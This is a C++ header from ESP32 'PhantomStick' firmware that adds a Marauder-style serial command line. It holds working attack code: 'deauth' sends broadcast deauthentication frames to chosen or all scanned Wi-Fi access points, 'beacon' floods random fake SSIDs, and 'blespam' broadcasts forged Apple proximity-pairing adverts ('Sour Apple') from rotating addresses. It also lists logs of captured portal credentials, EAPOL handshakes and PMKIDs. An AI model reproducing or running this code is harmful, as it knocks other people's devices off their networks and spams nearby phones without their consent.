// =============================================================================
//  SerialCli.h  -  Marauder-style serial command line, usable alongside the
//     on-device UI. Runs over USB serial @115200. Type 'help'.
//     Note: WiFi commands check WifiCtl::isActive() so they won't collide
//     with an open WiFi app; there's no such guard for BLE, so don't run
//     'blespam' while a BLE screen is also open.
// =============================================================================
#pragma once
#include <Arduino.h>
#include <M5Unified.h>
#include <LittleFS.h>
#include <esp_random.h>
#include <NimBLEDevice.h>
#include "config.h"
#include "Settings.h"
#include "Storage.h"
#include "apps/wifi/WifiCommon.h"
#include "ui/Theme.h"
extern "C" {
  #include "nimble/nimble/host/include/host/ble_hs.h"
}
#ifndef BLE_OWN_ADDR_RANDOM
#define BLE_OWN_ADDR_RANDOM 1
#endif

namespace SerialCli {

inline ApInfo   s_scan[MAX_SCAN_RESULTS];
inline int      s_scanN = 0;

inline bool     s_beaconRun = false;
inline uint8_t  s_beaconCh  = 1;
inline uint32_t s_beaconT   = 0;
inline uint32_t s_beaconSent = 0;

inline bool               s_bleRun = false;
inline NimBLEAdvertising* s_adv    = nullptr;
inline uint32_t           s_bleT   = 0;

inline void printHelp() {
    Serial.println(F(
        "PhantomStick CLI - commands:\r\n"
        "  help                      this list\r\n"
        "  status                    uptime/heap/battery/xp\r\n"
        "  version                   firmware version\r\n"
        "  restart                   reboot the device\r\n"
        "  scan                      wifi AP scan -> table\r\n"
        "  beacon start|stop         flood random-SSID beacons\r\n"
        "  deauth <bssid|all> [sec]  burst deauth (needs a prior scan)\r\n"
        "  blespam start|stop        Sour Apple BLE advert spam\r\n"
        "  ls                        list captured log files\r\n"
        "  cat <file>                print a text log\r\n"
        "  rm <file>                 delete a log file\r\n"
        "  xp add <n>                award pet XP\r\n"
        "  theme <0-3>               switch theme"));
}

inline void printStatus() {
    Serial.printf("%s v%s\r\n", FW_NAME, FW_VERSION);
    Serial.printf("uptime: %lus  heap: %u KB free\r\n",
                  (unsigned long)(millis()/1000), (unsigned)(ESP.getFreeHeap()/1024));
    int lvl = M5.Power.getBatteryLevel();
    Serial.printf("battery: %d%%  charging: %d\r\n", lvl, (int)M5.Power.isCharging());
    Serial.printf("pet: lvl %d  xp %lu\r\n", settings.level(), (unsigned long)settings.xp);
    Serial.printf("wifi raw active: %s\r\n", WifiCtl::isActive() ? "yes" : "no");
    Serial.printf("fs: %u / %u KB used\r\n",
                  (unsigned)(Storage::usedBytes()/1024), (unsigned)(Storage::totalBytes()/1024));
}

inline void doScan() {
    if (WifiCtl::isActive()) { Serial.println(F("busy: close the active WiFi app first")); return; }
    Serial.println(F("scanning..."));
    s_scanN = WifiCtl::scan(s_scan, MAX_SCAN_RESULTS);
    Serial.printf("%d APs:\r\n", s_scanN);
    Serial.println(F("  #  SSID                 BSSID             CH RSSI ENC"));
    for (int i = 0; i < s_scanN; ++i) {
        char bssid[18];
        snprintf(bssid, sizeof(bssid), "%02X:%02X:%02X:%02X:%02X:%02X",
                 s_scan[i].bssid[0], s_scan[i].bssid[1], s_scan[i].bssid[2],
                 s_scan[i].bssid[3], s_scan[i].bssid[4], s_scan[i].bssid[5]);
        Serial.printf("  %2d %-20.20s %s %2d %4d %s\r\n",
                      i, s_scan[i].ssid, bssid, s_scan[i].channel, (int)s_scan[i].rssi,
                      WifiCtl::encName(s_scan[i].enc));
    }
}

inline void beaconTick() {
    if (!s_beaconRun) return;
    uint8_t frame[128];
    const char* cs = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789";
    char ssid[16]; int len = 6 + esp_random() % 8;
    for (int i = 0; i < len; ++i) ssid[i] = cs[esp_random() % 62];
    ssid[len] = 0;
    for (int i = 0; i < 10; ++i) {
        uint8_t mac[6] = {0x24,0x02,0x04,(uint8_t)esp_random(),(uint8_t)esp_random(),(uint8_t)esp_random()};
        int flen = WifiCtl::buildBeacon(frame, ssid, mac, s_beaconCh);
        if (WifiCtl::send(frame, flen)) s_beaconSent++;
    }
    s_beaconCh = (s_beaconCh % 11) + 1;
    WifiCtl::setChannel(s_beaconCh);
}

inline void beaconStart() {
    if (WifiCtl::isActive()) { Serial.println(F("busy: close the active WiFi app first")); return; }
    WifiCtl::beginRaw(1); s_beaconCh = 1; s_beaconSent = 0; s_beaconRun = true;
    Serial.println(F("beacon spam started"));
}
inline void beaconStop() {
    if (!s_beaconRun) return;
    WifiCtl::stop(); s_beaconRun = false;
    Serial.printf("beacon spam stopped (%lu frames)\r\n", (unsigned long)s_beaconSent);
}

inline void deauthBurst(const String& target, int secs) {
    if (WifiCtl::isActive()) { Serial.println(F("busy: close the active WiFi app first")); return; }
    if (s_scanN == 0) { Serial.println(F("run 'scan' first")); return; }
    if (secs < 1) secs = 5;
    if (secs > 20) secs = 20;
    static const uint8_t bcast[6] = {0xff,0xff,0xff,0xff,0xff,0xff};
    bool all = target.equalsIgnoreCase("all");
    int idx = -1;
    if (!all) {
        for (int i = 0; i < s_scanN; ++i) {
            char bssid[18];
            snprintf(bssid, sizeof(bssid), "%02X:%02X:%02X:%02X:%02X:%02X",
                     s_scan[i].bssid[0], s_scan[i].bssid[1], s_scan[i].bssid[2],
                     s_scan[i].bssid[3], s_scan[i].bssid[4], s_scan[i].bssid[5]);
            if (target.equalsIgnoreCase(bssid)) { idx = i; break; }
        }
        if (idx < 0) { Serial.println(F("bssid not found in last scan")); return; }
    }
    Serial.printf("deauth: %s for %ds...\r\n", all ? "ALL APs" : target.c_str(), secs);
    WifiCtl::beginRaw(all ? s_scan[0].channel : s_scan[idx].channel);
    uint32_t t0 = millis(), sent = 0;
    while (millis() - t0 < (uint32_t)secs * 1000UL) {
        uint8_t f[26];
        if (all) {
            for (int i = 0; i < s_scanN; ++i) {
                WifiCtl::setChannel(s_scan[i].channel);
                int len = WifiCtl::buildDeauth(f, s_scan[i].bssid, bcast, 7);
                if (WifiCtl::send(f, len)) sent++;
            }
        } else {
            int len = WifiCtl::buildDeauth(f, s_scan[idx].bssid, bcast, 7);
            if (WifiCtl::send(f, len)) sent++;
        }
        delay(1);
    }
    WifiCtl::stop();
    Serial.printf("deauth done: %lu frames\r\n", (unsigned long)sent);
}

inline std::string appleProximity() {
    std::string d(23, '\0');
    d[0]=0x4C; d[1]=0x00; d[2]=0x0F; d[3]=0x05; d[4]=(char)0xC1;
    d[5]=0x27; d[6]=(char)esp_random(); d[7]=(char)esp_random(); d[8]=(char)esp_random();
    d[9]=0x10; d[10]=0x05; d[11]=0x50; d[12]=(char)esp_random();
    for (size_t i = 13; i < d.size(); ++i) d[i] = (char)esp_random();
    return d;
}

inline void bleTick() {
    if (!s_bleRun || millis() - s_bleT < 8) return;
    s_bleT = millis();
    NimBLEAdvertisementData ad; ad.setFlags(0x06);
    ad.setManufacturerData(appleProximity());
    uint8_t a[6]; esp_fill_random(a, 6); a[5] |= 0xC0; ble_hs_id_set_rnd(a);
    s_adv->stop(); s_adv->setAdvertisementData(ad); s_adv->start();
}
inline void bleStart() {
    if (s_bleRun) return;
    NimBLEDevice::init("");
    NimBLEDevice::setPower(ESP_PWR_LVL_P9);
    NimBLEDevice::setOwnAddrType(BLE_OWN_ADDR_RANDOM);
    s_adv = NimBLEDevice::getAdvertising();
    s_adv->setMinInterval(0x20); s_adv->setMaxInterval(0x20);
    s_bleRun = true; s_bleT = 0;
    Serial.println(F("ble spam started"));
}
inline void bleStop() {
    if (!s_bleRun) return;
    if (s_adv) s_adv->stop();
    NimBLEDevice::deinit(true); s_adv = nullptr; s_bleRun = false;
    Serial.println(F("ble spam stopped"));
}

inline bool safePath(const String& name, char* out, size_t n) {
    if (!name.length() || name.indexOf('/') >= 0 || name.indexOf("..") >= 0) return false;
    snprintf(out, n, "/%s", name.c_str());
    return true;
}

inline void doLs() {
    static const char* files[] = {"/portal.log", "/wardrive.log", "/probes.log",
                                  "/eapol.log", "/pmkid.log", "/capture.pcap"};
    for (auto p : files) {
        File f = LittleFS.open(p, FILE_READ);
        if (f) { Serial.printf("  %-16s %u bytes\r\n", p + 1, (unsigned)f.size()); f.close(); }
    }
}

inline void handle(String line) {
    line.trim();
    if (!line.length()) return;
    int sp = line.indexOf(' ');
    String cmd  = sp < 0 ? line : line.substring(0, sp);
    String rest = sp < 0 ? ""   : line.substring(sp + 1);
    cmd.toLowerCase();

    if (cmd == "help")        printHelp();
    else if (cmd == "status") printStatus();
    else if (cmd == "version")Serial.printf("%s v%s\r\n", FW_NAME, FW_VERSION);
    else if (cmd == "restart"){ Serial.println(F("restarting...")); delay(200); ESP.restart(); }
    else if (cmd == "scan")   doScan();
    else if (cmd == "beacon") {
        if (rest == "start") beaconStart();
        else if (rest == "stop") beaconStop();
        else Serial.println(F("usage: beacon start|stop"));
    }
    else if (cmd == "deauth") {
        int sp2 = rest.indexOf(' ');
        String tgt = sp2 < 0 ? rest : rest.substring(0, sp2);
        int secs = sp2 < 0 ? 5 : rest.substring(sp2 + 1).toInt();
        if (!tgt.length()) Serial.println(F("usage: deauth <bssid|all> [sec]"));
        else deauthBurst(tgt, secs);
    }
    else if (cmd == "blespam") {
        if (rest == "start") bleStart();
        else if (rest == "stop") bleStop();
        else Serial.println(F("usage: blespam start|stop"));
    }
    else if (cmd == "ls") doLs();
    else if (cmd == "cat") {
        char path[40];
        if (!safePath(rest, path, sizeof(path))) { Serial.println(F("usage: cat <file>")); return; }
        File f = LittleFS.open(path, FILE_READ);
        if (!f) { Serial.println(F("not found")); return; }
        while (f.available()) Serial.write(f.read());
        f.close(); Serial.println();
    }
    else if (cmd == "rm") {
        char path[40];
        if (!safePath(rest, path, sizeof(path))) { Serial.println(F("usage: rm <file>")); return; }
        Serial.println(LittleFS.remove(path) ? F("removed") : F("not found"));
    }
    else if (cmd == "xp") {
        if (rest.startsWith("add ")) {
            settings.addXp(rest.substring(4).toInt());
            Serial.printf("xp -> %lu\r\n", (unsigned long)settings.xp);
        } else Serial.println(F("usage: xp add <n>"));
    }
    else if (cmd == "theme") {
        int t = rest.toInt();
        if (t >= 0 && t < THEME_COUNT) { settings.theme = t; settings.save(); Serial.println(F("ok")); }
        else Serial.println(F("usage: theme <0-3>"));
    }
    else Serial.println(F("unknown command, try 'help'"));
}

inline String s_buf;

inline void begin() {
    Serial.begin(115200);
    Serial.println();
    Serial.printf("=== %s v%s Serial CLI ===  type 'help'\r\n", FW_NAME, FW_VERSION);
}

inline void poll() {
    while (Serial.available()) {
        char c = (char)Serial.read();
        if (c == '\n' || c == '\r') {
            if (s_buf.length()) { handle(s_buf); s_buf = ""; }
        } else if (s_buf.length() < 120) {
            s_buf += c;
        }
    }
    beaconTick();
    bleTick();
}

} // namespace SerialCli
